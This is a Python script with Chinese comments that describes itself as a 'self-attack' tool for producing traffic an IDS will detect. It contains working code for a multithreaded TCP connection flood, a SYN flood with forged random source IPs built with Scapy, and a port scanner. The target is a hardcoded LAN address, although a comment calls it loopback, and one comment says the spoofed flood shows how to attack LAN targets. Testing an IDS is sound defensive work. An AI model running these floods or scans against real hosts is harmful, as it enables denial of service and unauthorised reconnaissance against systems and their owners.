import socket
import threading
import time
import random
from scapy.layers.inet import IP, TCP
from scapy.sendrecv import send

# ================= 配置部分 =================
# 目标 IP：设置为本地回环地址，实现自体攻击
TARGET_IP = "10.11.10.149"
# 目标端口：建议填写本机开放的端口，或者 IDS 正在监听的端口
# 如果没有开放服务，可以使用 80 或 443，连接会失败但会产生流量特征
TARGET_PORT = 80

class SelfAttacker:
    def __init__(self, target_ip, target_port):
        self.target_ip = target_ip
        self.target_port = target_port
        print(f"🚀 攻击模块已就绪，目标: {target_ip}:{target_port}")

    # ================= 应用层攻击 (推荐用于自体测试) =================
    # 使用 Socket 产生的流量会经过 Windows 协议栈，IDS 能够捕获

    def tcp_flood(self, duration=10, threads=50):
        print(f"\n🚨 开始 TCP 连接洪水 (自体攻击)...")

        def attack_worker():
            while self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    # 尝试连接 (即使端口不通，也会产生 SYN 包，IDS 能抓到)
                    s.connect_ex((self.target_ip, self.target_port))
                    s.close()
                except:
                    pass
                time.sleep(0.01) # 控制发包速率

        self.running = True
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=attack_worker)
            t.daemon = True
            t.start()
            threads_list.append(t)

        time.sleep(duration)
        self.running = False
        print(f"✅ TCP 洪水攻击结束")

    # ================= 网络层攻击 (Scapy - 伪造 IP) =================
    # 注意：Scapy 往 127.0.0.1 发包在 Windows 上通常无效，
    # 这部分主要用于展示如何伪造 IP 攻击局域网目标

    def spoofed_syn_flood(self, duration=5, count=1000):
        print(f"\n🚨 开始 IP 欺骗 SYN 洪水 (Scapy)...")
        print(f"   ⚠️ 注意：在 Windows 上攻击 127.0.0.1 可能无法被捕获，建议攻击局域网 IP 测试此功能")

        start_time = time.time()
        sent = 0

        while time.time() - start_time < duration and sent < count:
            # 伪造一个随机源 IP
            fake_ip = f"192.168.{random.randint(0,255)}.{random.randint(1,254)}"

            # 构造带有伪造源 IP 的 SYN 包
            packet = IP(src=fake_ip, dst=self.target_ip) / TCP(sport=random.randint(1024, 65535), dport=self.target_port, flags="S")

            try:
                send(packet, verbose=0)
                sent += 1
            except Exception as e:
                print(f"发送错误: {e}")
                break

            time.sleep(0.01) # 控制速率

        print(f"✅ IP 欺骗攻击结束，发送包数: {sent}")

    # ================= 端口扫描 =================
    def port_scan(self, start_port=1, end_port=1024):
        print(f"\n🔍 开始 本机端口扫描...")
        for port in range(start_port, end_port):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.1)
                result = s.connect_ex((self.target_ip, port))
                if result == 0:
                    print(f"   [+] 发现开放端口: {port}")
                s.close()
            except:
                pass
        print(f"✅ 端口扫描结束")

# ================= 主程序入口 =================
if __name__ == "__main__":
    attacker = SelfAttacker(TARGET_IP, TARGET_PORT)

    try:
        print("\n请选择攻击模式:")
        print("1. TCP 连接洪水 (推荐 - 能够被 IDS 捕获)")
        print("2. IP 欺骗 SYN 洪水 (Scapy - 仅对外部 IP 有效)")
        print("3. 本机端口扫描")

        choice = input("输入选项 (1-3): ")

        if choice == '1':
            # 建议先在本机开启一个服务（如 python -m http.server 80），或者接受连接失败产生的 RST 包
            attacker.tcp_flood(duration=15, threads=100)
        elif choice == '2':
            attacker.spoofed_syn_flood()
        elif choice == '3':
            attacker.port_scan()
        else:
            print("无效选项")

    except KeyboardInterrupt:
        print("\n🛑 攻击已停止。")
    except Exception as e:
        print(f"❌ 发生错误: {e}")